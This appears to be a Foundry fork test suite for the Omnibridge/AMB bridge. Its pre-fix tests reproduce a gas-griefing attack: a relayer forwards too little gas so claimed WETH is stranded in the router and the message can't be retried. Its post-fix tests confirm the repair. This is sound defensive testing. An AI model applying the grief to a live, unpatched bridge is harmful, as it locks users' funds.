// SPDX-License-Identifier: GPL-3.0
// NOTE: was ^0.8.20, but ForeignOmnibridge.sol is pinned to 0.7.5 and setUp has to deploy it.
pragma solidity 0.7.5;
pragma abicoder v2;

import {Test} from "forge-std/Test.sol";
import {ForeignOmnibridge} from "../contracts/upgradeable_contracts/ForeignOmnibridge.sol";
import {EternalStorageProxy} from "../contracts/upgradeability/EternalStorageProxy.sol";

interface IBridgeValidators {
    function addValidator(address _validator) external;
    function removeValidator(address _validator) external;
    function setRequiredSignatures(uint256 _requiredSignatures) external;
    function isValidator(address _validator) external view returns (bool);
    function requiredSignatures() external view returns (uint256);
    function validatorCount() external view returns (uint256);
}

interface IForeignAMB {
    function safeExecuteSignatures(bytes calldata _data, bytes calldata _signatures) external;

    function safeExecuteSignaturesWithGasLimit(bytes calldata _data, bytes calldata _signatures, uint32 _gas) external;

    function safeExecuteSignaturesWithAutoGasLimit(bytes calldata _data, bytes calldata _signatures) external;

    function executeSignatures(bytes calldata _data, bytes calldata _signatures) external;

    function relayedMessages(bytes32 _messageId) external view returns (bool);

    function messageCallStatus(bytes32 _messageId) external view returns (bool);

    function failedMessageReceiver(bytes32 _messageId) external view returns (address);

    function failedMessageSender(bytes32 _messageId) external view returns (address);
}

interface IFailedMessagesProcessor {
    function requestFailedMessageFix(bytes32 _messageId) external;
}

interface IERC20Balance {
    function balanceOf(address _account) external view returns (uint256);
}

// Tornado Nova's L1Unwrapper on Ethereum (verified source on Etherscan).
interface IL1Unwrapper {
    function owner() external view returns (address);

    function l1FeeReceiver() external view returns (address);

    function setL1FeeReceiver(address payable _receiver) external;
}

// Recipients used to exercise BasicOmnibridge._receiverCallback: a failed callback is tolerated
// (ReceiverCallbackFailed is emitted) except for the WETH router, where ForeignOmnibridge requires it.

/// @dev Implements onTokenBridged and records the call.
contract CallbackReceiver {
    address public token;
    uint256 public value;
    bytes public data;
    uint256 public calls;

    function onTokenBridged(address _token, uint256 _value, bytes calldata _data) external {
        token = _token;
        value = _value;
        data = _data;
        calls++;
    }
}

/// @dev Implements onTokenBridged but always rejects it.
contract RevertingCallbackReceiver {
    function onTokenBridged(address, uint256, bytes calldata) external pure {
        revert("rejected");
    }
}

/// @dev No onTokenBridged, no fallback, no receive: any call with calldata reverts.
contract NoCallbackReceiver {}

/// @dev No onTokenBridged, only receive(). receive() never handles calls with calldata, so
///      onTokenBridged still reverts (same shape as GnosisBridgeAdapter on Gnosis).
contract ReceiveOnlyReceiver {
    receive() external payable {}
}

/// @dev No onTokenBridged, but a fallback that accepts any call.
contract FallbackReceiver {
    uint256 public calls;

    fallback() external {
        calls++;
    }
}

// Environment: run in a fork environemnt in Ethereum
contract BasicOmnibridgeReceiverCallbackTest is Test {
    event ReceiverCallbackFailed(
        address indexed recipient, address indexed token, uint256 value, bytes32 indexed messageId
    );

    address constant OMNIBRIDGE = 0x88ad09518695c6c3712AC10a214bE5109a655671;
    address constant AMB = 0x4C36d2919e407f0Cc2Ee3c993ccF8ac26d9CE64e;
    address constant WETH_ROUTER = 0xa6439Ca0FCbA1d0F80df0bE6A17220feD9c9038a;
    address constant L1_UNWRAPPER = 0x3F615bA21Bc6Cc5D4a6D798c5950cc5c42937fbd;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant BRIDGE_OWNER = 0x42F38ec5A75acCEc50054671233dfAC9C0E7A3F6;
    address constant VALIDATOR_CONTRACT = 0xed84a648b3c51432ad0fD1C2cD2C45677E9d4064;
    address constant HOME_OMNIBRIDGE = 0xf6A78083ca3e2a662D6dd1703c939c8aCE2e268d;
    address constant ATTACKER = 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266;

    // Gas the attacker forwards to the mediator: enough for the claim itself, not enough for
    // the router's unwrap callback on top of it. Measured on a mainnet fork for this 100 WETH
    // claim (block ~25.72M):
    //   <  87_000  whole tx reverts — the mediator itself OOGs, _validateExecutionStatus catches it
    //   87_000..131_000  GRIEF — WETH lands in the router, onTokenBridged OOGs, message burnt
    //   >= 131_250  honest delivery — recipient receives 100 ETH
    uint32 constant GRIEF_GAS = 100000;

    //messageId = MESSAGE_PACKING_VERSION | bridgeId | bytes32(nonce) = (keccak256(uint256(100), homeAMB) masked), with a nonce far above the live one.
    bytes32 constant MOCK_MESSAGE_ID = 0x00050000a7823d6f1e31569f51861e345b30c6bebf70ebe70000010000000000;

    // state variables
    address bridgeValidator;
    uint256 bridgeValidatorPrivateKey;
    uint256 constant WETH_AMOUNT = 100 ether;
    address recipient;
    bytes messageData;
    bytes messageSignatures;
    ForeignOmnibridge newForeignOmnibridgeImpl;

    function setUp() public {
        newForeignOmnibridgeImpl = new ForeignOmnibridge("on_ETH", WETH_ROUTER, L1_UNWRAPPER);

        // create mock bridge validator + add into validator list + set threshold to 1
        bridgeValidator = _createMockBridgeValidator();

        recipient = makeAddr("recipient");

        // create mock WETH claim message
        messageData = _createMockWETHClaimMessage(MOCK_MESSAGE_ID);

        // sign mock message from mock bridge validator
        messageSignatures = _signMessage(messageData);

        assertTrue(IBridgeValidators(VALIDATOR_CONTRACT).isValidator(bridgeValidator), "validator not added");
        assertEq(IBridgeValidators(VALIDATOR_CONTRACT).requiredSignatures(), 1, "threshold not 1");
        assertFalse(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message id already relayed");
    }

    // Before the fix
    // Use the current implementation in fork environment
    function test_preFix_safeExecuteSignaturesWithGasLimit_strandsWethInRouter() public {
        // Pre condition
        uint256 recipientWethBefore = IERC20Balance(WETH).balanceOf(recipient);
        uint256 routerWethBefore = IERC20Balance(WETH).balanceOf(WETH_ROUTER);
        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);
        uint256 recipientEthBefore = recipient.balance;

        assertEq(recipientWethBefore, 0, "fresh recipient should hold no WETH");
        assertEq(recipientEthBefore, 0, "fresh recipient should hold no ETH");
        assertGe(bridgeWethBefore, WETH_AMOUNT, "bridge cannot cover the claim");

        // Attack: call safeExecuteSignaturesWithGasLimit with mock message and gasLimit = GRIEF_GAS.
        // Permissionless — the signatures are what authorise the claim, so anyone can pick the
        // gas limit that is forwarded to the mediator.
        vm.prank(ATTACKER);
        IForeignAMB(AMB).safeExecuteSignaturesWithGasLimit(messageData, messageSignatures, GRIEF_GAS);

        // Post condition:
        // Expected result: WETH is stored in Router instead of transferring to recipient.
        // _handleTokens already moved WETH to the router; only the onTokenBridged callback ran
        // out of gas, and BasicOmnibridge.sol:470 ignores its return value, so the claim is
        // still marked relayed and cannot be retried.
        assertEq(
            IERC20Balance(WETH).balanceOf(OMNIBRIDGE),
            bridgeWethBefore - WETH_AMOUNT,
            "bridge should have released WETH"
        );
        assertEq(
            IERC20Balance(WETH).balanceOf(WETH_ROUTER),
            routerWethBefore + WETH_AMOUNT,
            "WETH should be stuck in the router"
        );
        assertEq(IERC20Balance(WETH).balanceOf(recipient), recipientWethBefore, "recipient must not get WETH");
        assertEq(recipient.balance, recipientEthBefore, "recipient must not get unwrapped ETH");
        assertTrue(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message should be burnt as relayed");
    }

    /**
     * @dev Same grief through the other relay path. Plain executeSignatures takes the gas limit
     *      from the message header rather than from the caller, so the attacker starves it by
     *      crafting the header instead of by picking an argument.
     *
     *      executeSignatures does not revert on a failed mediator call,
     *      it records the outcome — and because the mediator call *succeeded* (only the discarded
     *      callback failed) the AMB marks the message as executed. That closes the rollback path,
     *      since requestFailedMessageFix requires !messageCallStatus.
     */
    function test_preFix_executeSignatures_strandsWethAndBlocksFix() public {
        bytes memory message = _createMockWETHClaimMessage(MOCK_MESSAGE_ID, GRIEF_GAS);
        bytes memory signatures = _signMessage(message);

        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        vm.prank(ATTACKER);
        IForeignAMB(AMB).executeSignatures(message, signatures);

        // WETH left the bridge but never reached the recipient.
        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore - WETH_AMOUNT, "bridge released the WETH");
        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), WETH_AMOUNT, "WETH stranded in the router");
        assertEq(recipient.balance, 0, "recipient must not get unwrapped ETH");

        // Recorded as a SUCCESSFUL execution, which is what removes the recovery path.
        assertTrue(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message relayed");
        assertTrue(IForeignAMB(AMB).messageCallStatus(MOCK_MESSAGE_ID), "recorded as success pre-fix");

        vm.expectRevert();
        IFailedMessagesProcessor(OMNIBRIDGE).requestFailedMessageFix(MOCK_MESSAGE_ID);
    }

    /**
     * @dev The AutoGasLimit path is structurally immune, before and after the fix. It forwards
     *      0xffffffff, so EIP-150 hands the mediator 63/64 of whatever is left and the AMB keeps
     *      only 1/64. For the AMB to have enough gas to finish its own bookkeeping, the mediator
     *      must have received ~63x that — always far above the grief band. So the outcome is
     *      binary: either the whole transaction reverts, or the claim completes correctly.
     *      Verified by sweeping tx gas from 200k to 3M: zero grief windows, first success at 275k.
     */
    function test_preFix_safeExecuteSignaturesWithAutoGasLimit_revertsOrDelivers() public {
        _assertAutoGasLimitRevertsOrDelivers();
    }
    // After the fix
    // Use the fixed environment for the newly deployed contract.
    //
    // With the guard in BasicOmnibridge._receiverCallback in place, the forwarded gas falls into
    // three bands for this 100 WETH claim (see GRIEF_GAS above for the pre-fix measurements):
    //     <  87_000            the mediator itself runs out of gas          -> revert
    //     87_000 .. 131_000    the callback is starved, guard catches it    -> revert (was the grief)
    //     >= 131_250           enough for the unwrap                        -> recipient gets 100 ETH
    // HONEST_GAS is picked comfortably past the top of that band.
    uint32 constant BELOW_GRIEF_GAS = 50000;
    uint32 constant HONEST_GAS = 200000;

    // Transaction-level budget for the AutoGasLimit path. Measured threshold is 275,000; below it
    // the relay reverts as a whole, and no value anywhere in 200k..3M produces a grief.
    uint256 constant AUTO_STARVED_TX_GAS = 200000;

    /// @dev Below the grief band: the claim reverts outright and no state survives.
    function test_postFix_belowGriefGas_reverts() public {
        _upgradeToFixedImplementation();

        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        vm.prank(ATTACKER);
        vm.expectRevert();
        IForeignAMB(AMB).safeExecuteSignaturesWithGasLimit(messageData, messageSignatures, BELOW_GRIEF_GAS);

        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore, "no WETH should leave the bridge");
        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), 0, "nothing stranded in the router");
        assertEq(IERC20Balance(WETH).balanceOf(recipient), 0, "recipient must not get WETH");
        assertEq(recipient.balance, 0, "recipient must not get ETH");
        assertFalse(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message must stay replayable");
    }

    /// @dev At GRIEF_GAS itself — the exact value that stranded WETH before the fix.
    function test_postFix_atGriefGas_reverts() public {
        _upgradeToFixedImplementation();

        vm.prank(ATTACKER);
        vm.expectRevert();
        IForeignAMB(AMB).safeExecuteSignaturesWithGasLimit(messageData, messageSignatures, GRIEF_GAS);

        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), 0, "grief must no longer be possible");
        assertFalse(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message must stay replayable");
    }

    /// @dev Above the grief band: the claim settles and the router unwraps to the recipient.
    function test_postFix_aboveGriefGas_delivers() public {
        _upgradeToFixedImplementation();

        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        vm.prank(ATTACKER);
        IForeignAMB(AMB).safeExecuteSignaturesWithGasLimit(messageData, messageSignatures, HONEST_GAS);

        assertEq(
            IERC20Balance(WETH).balanceOf(OMNIBRIDGE),
            bridgeWethBefore - WETH_AMOUNT,
            "bridge should have released WETH"
        );
        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), 0, "router should have unwrapped everything");
        assertEq(IERC20Balance(WETH).balanceOf(recipient), 0, "recipient receives ETH, not WETH");
        assertEq(recipient.balance, WETH_AMOUNT, "recipient should receive the unwrapped ETH");
        assertTrue(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message should be relayed");
    }

    /**
     * @dev The other relay path. Plain executeSignatures ignores any caller-supplied gas and uses
     *      the gasLimit baked into the message header, and unlike the safeExecuteSignatures*
     *      variants it does NOT revert when the mediator call fails — it records the failure.
     */
    function test_postFix_executeSignatures_starvedHeaderGasLimitIsRecoverable() public {
        _upgradeToFixedImplementation();

        bytes32 messageId = bytes32(uint256(MOCK_MESSAGE_ID) + 2);
        bytes memory message = _createMockWETHClaimMessage(messageId, GRIEF_GAS);
        bytes memory signatures = _signMessage(message);

        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        // Does not revert: plain executeSignatures swallows the failed mediator call.
        vm.prank(ATTACKER);
        IForeignAMB(AMB).executeSignatures(message, signatures);

        // Nothing moved — no WETH released, nothing stranded in the router.
        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore, "no WETH should be released");
        assertEq(IERC20Balance(WETH).balanceOf(WETH_ROUTER), 0, "nothing should be stranded in the router");
        assertEq(IERC20Balance(WETH).balanceOf(recipient), 0, "recipient must not get WETH");
        assertEq(recipient.balance, 0, "recipient must not get unwrapped ETH");

        // Recorded as a failed message rather than a successful one.
        assertTrue(IForeignAMB(AMB).relayedMessages(messageId), "message should be marked relayed");
        assertFalse(IForeignAMB(AMB).messageCallStatus(messageId), "call status should be failure");
        assertEq(IForeignAMB(AMB).failedMessageReceiver(messageId), OMNIBRIDGE, "failed receiver");
        assertEq(IForeignAMB(AMB).failedMessageSender(messageId), HOME_OMNIBRIDGE, "failed sender");

        // And the rollback path is open: this passes a fixFailedMessage request back to the
        // Home mediator, which returns the tokens to the original sender.
        IFailedMessagesProcessor(OMNIBRIDGE).requestFailedMessageFix(messageId);
    }

    /// @dev Same result as pre-fix: the guard changes nothing on a path that was never griefable.
    function test_postFix_safeExecuteSignaturesWithAutoGasLimit_revertsOrDelivers() public {
        _upgradeToFixedImplementation();
        _assertAutoGasLimitRevertsOrDelivers();
    }

    // Callback outcomes
    //
    // For ordinary recipients a failed onTokenBridged call is tolerated as before: the tokens are
    // delivered and ReceiverCallbackFailed is emitted. Only the WETH router must succeed; if it
    // does not, the whole message fails and the sender is refunded through requestFailedMessageFix.
    // These tests relay with plain executeSignatures and a generous header gas limit, so any
    // failure comes from the recipient, not from gas.

    /// @dev Behaviour change, pre-fix: a contract without onTokenBridged or fallback still got the
    ///      tokens, because the failed callback was ignored.
    function test_preFix_callback_contractWithoutHandler_stillReceivesTokens() public {
        address receiver = address(new NoCallbackReceiver());
        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        _relayClaim(receiver, hex"1234");

        assertEq(IERC20Balance(WETH).balanceOf(receiver), WETH_AMOUNT, "tokens delivered despite failed callback");
        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore - WETH_AMOUNT, "bridge released WETH");
        assertTrue(IForeignAMB(AMB).messageCallStatus(MOCK_MESSAGE_ID), "recorded as success pre-fix");
    }

    /// @dev Handler succeeds: tokens are delivered and the callback sees the bridged arguments.
    function test_postFix_callback_contractWithHandler_delivers() public {
        _upgradeToFixedImplementation();
        CallbackReceiver receiver = new CallbackReceiver();

        _relayClaim(address(receiver), hex"1234");

        _assertDelivered(address(receiver));
        assertEq(receiver.calls(), 1, "callback should run once");
        assertEq(receiver.token(), WETH, "callback token");
        assertEq(receiver.value(), WETH_AMOUNT, "callback value");
        assertEq(receiver.data(), hex"1234", "callback data");
    }

    /// @dev No handler, but a fallback that accepts the call: still delivers.
    function test_postFix_callback_contractWithAcceptingFallback_delivers() public {
        _upgradeToFixedImplementation();
        FallbackReceiver receiver = new FallbackReceiver();

        _relayClaim(address(receiver), hex"1234");

        _assertDelivered(address(receiver));
        assertEq(receiver.calls(), 1, "fallback should run once");
    }

    /// @dev EOA recipient: no callback is made, tokens are delivered.
    function test_postFix_callback_eoaRecipient_deliversWithoutCallback() public {
        _upgradeToFixedImplementation();
        address eoa = makeAddr("eoaRecipient");

        _relayClaim(eoa, hex"1234");

        _assertDelivered(eoa);
    }

    /// @dev No handler and no fallback: the callback reverts, but the tokens are still delivered
    ///      and the failure is reported through ReceiverCallbackFailed.
    function test_postFix_callback_contractWithoutHandlerOrFallback_deliversAndEmitsFailure() public {
        _upgradeToFixedImplementation();
        _assertDeliveredWithFailedCallback(address(new NoCallbackReceiver()), hex"1234");
    }

    /// @dev receive() alone does not handle onTokenBridged (it carries calldata), so the callback
    ///      reverts; the tokens are still delivered and the failure is reported.
    function test_postFix_callback_receiveOnlyContract_deliversAndEmitsFailure() public {
        _upgradeToFixedImplementation();
        _assertDeliveredWithFailedCallback(address(new ReceiveOnlyReceiver()), hex"1234");
    }

    /// @dev Handler exists but reverts: the tokens are still delivered and the failure is reported.
    function test_postFix_callback_revertingHandler_deliversAndEmitsFailure() public {
        _upgradeToFixedImplementation();
        _assertDeliveredWithFailedCallback(address(new RevertingCallbackReceiver()), hex"1234");
    }

    /// @dev The WETH router rejects a payload that is not a 20-byte address. Pre-fix this stranded
    ///      the WETH in the router; now the message fails and nothing is left there.
    function test_postFix_callback_routerRejectsBadPayload_failsAndIsRefundable() public {
        _upgradeToFixedImplementation();
        _assertFailsAndIsRefundable(WETH_ROUTER, "");
    }

    /// @dev Through safeExecuteSignaturesWithGasLimit a failed callback on an ordinary recipient no
    ///      longer reverts the relay: the claim settles, the tokens are delivered and the failure is reported.
    function test_postFix_callback_contractWithoutHandler_safeExecuteDelivers() public {
        _upgradeToFixedImplementation();
        address receiver = address(new NoCallbackReceiver());
        bytes memory message = _createClaimMessage(MOCK_MESSAGE_ID, receiver, hex"1234", 1000000);
        bytes memory signatures = _signMessage(message);
        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        vm.expectEmit(true, true, true, true, OMNIBRIDGE);
        emit ReceiverCallbackFailed(receiver, WETH, WETH_AMOUNT, MOCK_MESSAGE_ID);
        vm.prank(ATTACKER);
        IForeignAMB(AMB).safeExecuteSignaturesWithGasLimit(message, signatures, HONEST_GAS);

        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore - WETH_AMOUNT, "bridge released WETH");
        _assertDelivered(receiver);
    }

    // L1Unwrapper
    //
    // The L1Unwrapper unwraps the WETH, pays value - l1Fee to the recipient and l1Fee to tx.origin (while
    // l1FeeReceiver is unset), both with send (2,300 gas) and a Sacrifice contract when the send fails.
    // A claimer whose code rejects the send stands in for an EIP-7702 claimer whose delegate rejects the
    // stipend: the e2e profile runs cancun, which has no EIP-7702, and the L1Unwrapper only sees a failed send.
    //
    // Gas use here follows cancun, not Glamsterdam. Under cancun the gas tests below also pass without the
    // L1Unwrapper check (checked at 1k-gas steps on both routes): the callback never runs out of gas while the
    // mediator can still finish, so there is no strand to catch. They guard the fixed behaviour on every route;
    // the strand band itself only appears under Glamsterdam's state-creation costs (docs/GLAMSTERDAM_UPGRADE.md).
    // The bad-payload test is the one that fails without the check: the callback reverts for a reason other
    // than gas, so the best-effort path would leave the WETH in the L1Unwrapper.

    uint256 constant L1_FEE = 0.01 ether;

    struct UnwrapCase {
        string name;
        address claimer;
        address recipient;
    }

    struct UnwrapBalances {
        uint256 bridgeWeth;
        uint256 unwrapperWeth;
        uint256 recipientEth;
        uint256 claimerEth;
    }

    /// @dev A router-style 20-byte payload fails the L1Unwrapper's `_data.length == 64` check. The message
    ///      fails and is refundable instead of leaving the WETH in the L1Unwrapper (the best-effort path would).
    function test_postFix_l1Unwrapper_rejectsBadPayload_failsAndIsRefundable() public {
        _upgradeToFixedImplementation();
        _assertFailsAndIsRefundable(L1_UNWRAPPER, abi.encodePacked(recipient));
    }

    /// @dev Header gas 1M through plain executeSignatures: every case is paid in full.
    function test_postFix_l1Unwrapper_executeSignatures_paysEveryCase() public {
        _upgradeToFixedImplementation();
        _feeToTxOrigin();
        UnwrapCase[4] memory cases = _unwrapCases();
        for (uint256 i = 0; i < cases.length; i++) {
            bytes32 messageId = bytes32(uint256(MOCK_MESSAGE_ID) + 100 + i);
            bytes memory message = _createClaimMessage(messageId, L1_UNWRAPPER, _unwrapPayload(cases[i]), 1000000);
            bytes memory signatures = _signMessage(message);
            uint256 snapshotId = vm.snapshot(); // one claim at a time, so the mediator's daily limit never binds
            UnwrapBalances memory before = _unwrapBalances(cases[i]);

            vm.prank(cases[i].claimer, cases[i].claimer);
            IForeignAMB(AMB).executeSignatures(message, signatures);

            assertTrue(IForeignAMB(AMB).messageCallStatus(messageId), cases[i].name);
            _assertPaidOrNothingMoved(cases[i], before, messageId, true);
            vm.revertTo(snapshotId);
        }
    }

    /// @dev A header gas limit too small for the callback: the message is recorded as failed and refundable,
    ///      and nothing is left in the L1Unwrapper. Before the fix the same claim settled with the WETH stranded.
    function test_postFix_l1Unwrapper_executeSignatures_starvedHeaderIsRecoverable() public {
        _upgradeToFixedImplementation();
        _feeToTxOrigin();
        UnwrapCase memory c = _unwrapCases()[3]; // rejecting claimer and contract recipient: two Sacrifices
        bytes32 messageId = bytes32(uint256(MOCK_MESSAGE_ID) + 110);
        bytes memory message = _createClaimMessage(messageId, L1_UNWRAPPER, _unwrapPayload(c), GRIEF_GAS);
        bytes memory signatures = _signMessage(message);
        UnwrapBalances memory before = _unwrapBalances(c);

        vm.prank(c.claimer, c.claimer);
        IForeignAMB(AMB).executeSignatures(message, signatures);

        assertTrue(IForeignAMB(AMB).relayedMessages(messageId), "message should be marked relayed");
        assertFalse(IForeignAMB(AMB).messageCallStatus(messageId), "call status should be failure");
        _assertPaidOrNothingMoved(c, before, messageId, true);
        IFailedMessagesProcessor(OMNIBRIDGE).requestFailedMessageFix(messageId);
    }

    /// @dev Every _gas from 60,000 to 700,000 through safeExecuteSignaturesWithGasLimit: each claim either
    ///      reverts with nothing moved or pays in full. At least one value in the sweep must pay.
    function test_postFix_l1Unwrapper_safeExecuteWithGasLimit_neverStrands() public {
        _upgradeToFixedImplementation();
        _feeToTxOrigin();
        UnwrapCase[4] memory cases = _unwrapCases();
        for (uint256 i = 0; i < cases.length; i++) {
            bytes32 messageId = bytes32(uint256(MOCK_MESSAGE_ID) + 120 + i);
            bytes memory message = _createClaimMessage(messageId, L1_UNWRAPPER, _unwrapPayload(cases[i]), 1000000);
            bytes memory signatures = _signMessage(message);
            bool paid;
            for (uint32 gas = 60000; gas <= 700000; gas += 10000) {
                bytes memory callData = abi.encodeWithSelector(
                    IForeignAMB.safeExecuteSignaturesWithGasLimit.selector, message, signatures, gas
                );
                paid = _claimOnceAndCheck(cases[i], messageId, callData, gasleft()) || paid;
            }
            assertTrue(paid, cases[i].name);
        }
    }

    /// @dev Every transaction gas budget from 150,000 to 1,200,000 through safeExecuteSignaturesWithAutoGasLimit:
    ///      each claim either reverts with nothing moved or pays in full. At least one budget must pay.
    function test_postFix_l1Unwrapper_safeExecuteWithAutoGasLimit_neverStrands() public {
        _upgradeToFixedImplementation();
        _feeToTxOrigin();
        UnwrapCase[4] memory cases = _unwrapCases();
        for (uint256 i = 0; i < cases.length; i++) {
            bytes32 messageId = bytes32(uint256(MOCK_MESSAGE_ID) + 130 + i);
            bytes memory message = _createClaimMessage(messageId, L1_UNWRAPPER, _unwrapPayload(cases[i]), 1000000);
            bytes memory callData = abi.encodeWithSelector(
                IForeignAMB.safeExecuteSignaturesWithAutoGasLimit.selector, message, _signMessage(message)
            );
            bool paid;
            for (uint256 txGas = 150000; txGas <= 1200000; txGas += 25000) {
                paid = _claimOnceAndCheck(cases[i], messageId, callData, txGas) || paid;
            }
            assertTrue(paid, cases[i].name);
        }
    }

    /// @dev Sends one claim with `_gas` as the call's gas budget, checks the outcome, then rolls the fork back.
    ///      Returns whether the claim paid.
    function _claimOnceAndCheck(UnwrapCase memory _c, bytes32 _messageId, bytes memory _callData, uint256 _gas)
        internal
        returns (bool ok)
    {
        uint256 snapshotId = vm.snapshot();
        UnwrapBalances memory before = _unwrapBalances(_c);
        vm.prank(_c.claimer, _c.claimer);
        (ok, ) = AMB.call{gas: _gas}(_callData);
        _assertPaidOrNothingMoved(_c, before, _messageId, ok);
        vm.revertTo(snapshotId);
    }

    /// @dev A claim either paid in full (recipient gets value - fee, tx.origin gets the fee) or moved nothing.
    ///      Either way no WETH may stay in the L1Unwrapper.
    function _assertPaidOrNothingMoved(
        UnwrapCase memory _c,
        UnwrapBalances memory _before,
        bytes32 _messageId,
        bool _txOk
    ) internal {
        UnwrapBalances memory a = _unwrapBalances(_c);
        assertEq(a.unwrapperWeth, _before.unwrapperWeth, "WETH stranded in the L1Unwrapper");
        if (_txOk && IForeignAMB(AMB).messageCallStatus(_messageId)) {
            assertEq(a.bridgeWeth, _before.bridgeWeth - WETH_AMOUNT, "bridge should release the WETH");
            assertEq(a.recipientEth, _before.recipientEth + WETH_AMOUNT - L1_FEE, "recipient not paid");
            assertEq(a.claimerEth, _before.claimerEth + L1_FEE, "fee not paid to tx.origin");
        } else {
            assertEq(a.bridgeWeth, _before.bridgeWeth, "WETH left the bridge on a failed claim");
            assertEq(a.recipientEth, _before.recipientEth, "recipient paid on a failed claim");
        }
    }

    /// @dev EOA or rejecting claimer, crossed with a fresh EOA or a rejecting contract recipient.
    function _unwrapCases() internal returns (UnwrapCase[4] memory c) {
        address eoaClaimer = makeAddr("eoaClaimer");
        address rejectingClaimer = makeAddr("rejectingClaimer");
        vm.etch(rejectingClaimer, type(NoCallbackReceiver).runtimeCode);
        address eoaRecipient = makeAddr("unwrapRecipient");
        address contractRecipient = address(new NoCallbackReceiver());
        c[0] = UnwrapCase("EOA claimer, EOA recipient", eoaClaimer, eoaRecipient);
        c[1] = UnwrapCase("rejecting claimer, EOA recipient", rejectingClaimer, eoaRecipient);
        c[2] = UnwrapCase("EOA claimer, contract recipient", eoaClaimer, contractRecipient);
        c[3] = UnwrapCase("rejecting claimer, contract recipient", rejectingClaimer, contractRecipient);
    }

    function _unwrapPayload(UnwrapCase memory _c) internal pure returns (bytes memory) {
        return abi.encode(_c.recipient, L1_FEE);
    }

    function _unwrapBalances(UnwrapCase memory _c) internal view returns (UnwrapBalances memory b) {
        b.bridgeWeth = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);
        b.unwrapperWeth = IERC20Balance(WETH).balanceOf(L1_UNWRAPPER);
        b.recipientEth = _c.recipient.balance;
        b.claimerEth = _c.claimer.balance;
    }

    /// @dev Makes the L1Unwrapper pay its fee to tx.origin, the route that needs the second Sacrifice.
    function _feeToTxOrigin() internal {
        IL1Unwrapper unwrapper = IL1Unwrapper(L1_UNWRAPPER);
        if (unwrapper.l1FeeReceiver() != address(0)) {
            vm.prank(unwrapper.owner());
            unwrapper.setL1FeeReceiver(payable(address(0)));
        }
    }

    /// @dev Relays a WETH claim to `_to` with plain executeSignatures and a 1,000,000 header gas limit.
    function _relayClaim(address _to, bytes memory _payload) internal {
        bytes memory message = _createClaimMessage(MOCK_MESSAGE_ID, _to, _payload, 1000000);
        bytes memory signatures = _signMessage(message);
        vm.prank(ATTACKER);
        IForeignAMB(AMB).executeSignatures(message, signatures);
    }

    function _assertDelivered(address _to) internal {
        assertEq(IERC20Balance(WETH).balanceOf(_to), WETH_AMOUNT, "recipient should receive WETH");
        assertTrue(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message should be relayed");
        assertTrue(IForeignAMB(AMB).messageCallStatus(MOCK_MESSAGE_ID), "message should succeed");
    }

    /// @dev Relays a claim to an ordinary recipient whose callback fails, and checks that the tokens
    ///      are delivered, the message succeeds, and ReceiverCallbackFailed is emitted by the mediator.
    function _assertDeliveredWithFailedCallback(address _to, bytes memory _payload) internal {
        bytes memory message = _createClaimMessage(MOCK_MESSAGE_ID, _to, _payload, 1000000);
        bytes memory signatures = _signMessage(message);
        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);

        vm.expectEmit(true, true, true, true, OMNIBRIDGE);
        emit ReceiverCallbackFailed(_to, WETH, WETH_AMOUNT, MOCK_MESSAGE_ID);
        vm.prank(ATTACKER);
        IForeignAMB(AMB).executeSignatures(message, signatures);

        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore - WETH_AMOUNT, "bridge released WETH");
        _assertDelivered(_to);
    }

    /// @dev Relays a claim whose callback fails and checks that nothing moved, the message is
    ///      recorded as failed, and the refund can be requested.
    function _assertFailsAndIsRefundable(address _to, bytes memory _payload) internal {
        uint256 bridgeWethBefore = IERC20Balance(WETH).balanceOf(OMNIBRIDGE);
        uint256 recipientWethBefore = IERC20Balance(WETH).balanceOf(_to);

        _relayClaim(_to, _payload);

        assertEq(IERC20Balance(WETH).balanceOf(OMNIBRIDGE), bridgeWethBefore, "no WETH should be released");
        assertEq(IERC20Balance(WETH).balanceOf(_to), recipientWethBefore, "recipient must not get WETH");
        assertTrue(IForeignAMB(AMB).relayedMessages(MOCK_MESSAGE_ID), "message should be marked relayed");
        assertFalse(IForeignAMB(AMB).messageCallStatus(MOCK_MESSAGE_ID), "call status should be failure");
        assertEq(IForeignAMB(AMB).failedMessageReceiver(MOCK_MESSAGE_ID), OMNIBRIDGE, "failed receiver");
        assertEq(IForeignAMB(AMB).failedMessageSender(MOCK_MESSAGE_ID), HOME_OMNIBRIDGE, "failed sender");

        // Anyone can request the refund; it sends fixFailedMessage back to the Home mediator.
        IFailedMessagesProcessor(OMNIBRIDGE).requestFailedMessageFix(MOCK_MESSAGE_ID);
    }

    /**
